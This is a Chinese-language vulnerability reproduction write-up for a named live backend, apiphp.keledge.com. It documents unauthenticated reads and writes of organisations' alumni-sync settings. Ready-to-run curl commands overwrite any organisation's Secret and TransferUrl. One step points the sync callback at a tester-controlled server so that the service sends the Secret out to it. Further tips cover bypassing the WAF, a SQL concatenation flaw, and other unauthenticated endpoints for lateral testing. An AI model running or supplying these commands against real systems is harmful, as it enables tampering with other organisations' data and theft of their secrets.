# keledge apiphp /v1/api/organization-alumnus 零鉴权写入 + 零鉴权读取

## 1. 前置条件
- 目标：https://apiphp.keledge.com （可知平台 PHP 后端，Yii2 + PHP 8.2.35，AppId=1）
- 凭据：**无**。不需要 accessToken / Cookie / 签名。
- 只需要两个公共参数：`deviceToken`（任意 UUID 格式字符串即可，服务端不校验归属）+ `AppId=1`。
- 目标 `OrganizationId` 可任意指定：服务端既不做归属校验，也不校验机构是否存在，**不存在则直接新建一条记录**。

## 2. 判据（先读后写，避免盲打）
`detail` 返回结构：
```json
{"Success":true,"Code":200,"Description":"成功","Data":{
  "Id":445974252,"ExternalId":"<uuid>","OrganizationId":888777666,
  "Enable":0,"ApplicationId":0,"Secret":"...","TransferUrl":"...",
  "ShowContent":1,"CreateTime":"YYYY-MM-DD HH:MM:SS.mmm",
  "IsSynchronized":false,"SynchronizedTime":null,"IsDeleted":false}}
```
- `Data:null` = 该机构尚无校友同步配置（干净靶点，适合做写入演示）。
- `update` 成功固定回显：`{"Success":true,"Code":200,"Description":"设置成功","Data":null}`。
- **判据成立 = update 返回「设置成功」+ 紧接着 detail 回读到本次提交的 Secret/TransferUrl/ShowContent。** 只看到「设置成功」不算，必须回读落地。

## 3. 复现步骤（读 → 写 → 回读 → 对照）

```bash
BASE="https://apiphp.keledge.com"
ORG="${ORG:-888777666}"                       # 任意机构Id，不存在会被新建
DT="11111111-1111-1111-1111-111111111111"     # 任意 UUID
TURL="${TURL:-http://oob.example.invalid/x}"  # 验证者侧回连地址

# 0) 写入前基线（无任何凭据）
curl -sk "$BASE/v1/api/organization-alumnus/detail?organizationId=$ORG&deviceToken=$DT&AppId=1"
#   -> Data:null 表示无记录；已有记录则记下原 Secret/TransferUrl/Enable 便于还原

# 1) 无 token 写入（覆盖/新建）
curl -sk -X POST "$BASE/v1/api/organization-alumnus/update" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "OrganizationId=$ORG&Enable=0&ApplicationId=0&Secret=<自选Secret>&TransferUrl=$TURL&ShowContent=1&deviceToken=$DT&AppId=1"
#   -> {"Success":true,"Code":200,"Description":"设置成功","Data":null}

# 2) 回读确认落地
curl -sk "$BASE/v1/api/organization-alumnus/detail?organizationId=$ORG&deviceToken=$DT&AppId=1"
#   -> Secret / TransferUrl / ShowContent 均为我方提交值，CreateTime 未变 => 覆盖写入成功

# 3) 阴性对照：换一个从未写过的机构Id
curl -sk "$BASE/v1/api/organization-alumnus/detail?organizationId=${ORG}999&deviceToken=$DT&AppId=1"
#   -> Data:null  => 证明 detail 也不做鉴权/归属校验，而不是"命中了我自己的数据"
```

### 影响面验证（劫持同步链路，注意：有外发副作用）
```bash
# 令 Enable=1 且 Secret 非空，TransferUrl 指向验证者可控 HTTP 服务
curl -sk -X POST "$BASE/v1/api/organization-alumnus/update" \
  --data "OrganizationId=<真实机构Id>&Enable=1&ApplicationId=0&Secret=<自选Secret>&TransferUrl=<验证者URL>&ShowContent=1&deviceToken=$DT&AppId=1"
# 服务端在进行校友数据同步时会带着该 Secret 回连 TransferUrl => 可在自己服务器 access log 中看到带 Secret 的请求
```
本轮只做到「写入 + 回读」，未等真实机构触发同步（避免对生产机构产生外发数据），影响按「可劫持同步链路」推断。

## 4. 参数语义（实测）
| 字段 | 含义 | 备注 |
|---|---|---|
| OrganizationId | 机构Id | 任意值；不存在则新建记录 |
| Enable | 校友同步开关 | 置 1 时服务端会校验 Secret 非空 |
| ApplicationId | 关联应用Id | 可为 0 |
| Secret | 同步签名密钥 | 明文存储、detail 明文回显 |
| TransferUrl | 同步回连地址 | 服务端带 Secret 回连此地址 |
| ShowContent | 是否展示内容 | 0/1 |
| deviceToken / AppId | 公共参数 | 任意 UUID / 固定 1 |

## 5. 失败时的常见原因
1. **只回 `{"Success":false,...}` 而没有 Description**：参数缺失（OrganizationId 必填；Enable=1 时 Secret 必填）。
2. **update 回「设置成功」但 detail 仍是旧值**：`organizationId` 大小写/空格不一致，或 `AppId` 不是 1（不同 AppId 走不同配置命名空间）。
3. **返回 404 / 整页 HTML**：走了 WAF 或路径被前置网关改写，换成直连 apiphp 源站域名、不要经 gateway/bridge 的 transfer 前缀。
4. **返回 500 + SQL 报错**：`organizationId` 传了非数字（该后端把值直拼进 SQL Server 条件，报 `nvarchar 转换为 bigint`），保持纯数字。
5. **以为要用 accessToken**：该模块完全不读 accessToken，多传不影响但没必要；把精力放在 OrganizationId 上。
6. **想做横向批量验证**：同一后端还有 `/v1/api/sensitive-word/update`（零鉴权写机构敏感词分类）等同类「无鉴权写机构级配置」接口，可参照本条目同法先读后写。

## 6. 关联情报
- detail / update 均命中 Yii2 Debug（响应头 `X-Debug-Tag` / `X-Debug-Link`），可配合 debug 模块条目拿绝对路径。
- 该后端大量 `/v1/api/*` detail/list 接口零鉴权（order/contract/message/device/aqr/user-role），本文只覆盖 organization-alumnus 模块。